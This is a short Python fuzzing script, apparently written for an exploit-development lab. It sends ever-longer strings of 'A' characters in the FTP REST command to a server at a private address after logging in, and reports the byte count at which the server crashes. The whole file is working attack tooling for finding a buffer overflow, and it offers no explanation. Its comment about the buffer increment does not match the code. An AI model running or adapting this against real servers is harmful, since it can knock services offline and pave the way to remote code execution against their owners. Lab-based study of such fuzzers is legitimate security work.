#!/usr/bin/env python3
import socket
import time

# Create an array of buffers with increments of 40.
buffer = ["A"]
counter = 50

while len(buffer) <= 30:
    buffer.append("A" * counter)
    counter = counter + 50

last_size = 0

for string in buffer:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect(('192.168.109.132', 1050))
        s.recv(1024)
        s.send(b'USER test\r\n')
        s.recv(1024)
        s.send(b'PASS test\r\n')
        s.recv(1024)
        s.send(('REST ' + string + '\r\n').encode())
        s.send(b'QUIT\r\n')
        s.close()
        print("Fuzzing REST with %s bytes" % len(string))
        last_size = len(string)
    except Exception as e:
        print("=" * 50)
        print("CRASHED at %s bytes!" % last_size)
        print("=" * 50)
        break

    time.sleep(1)
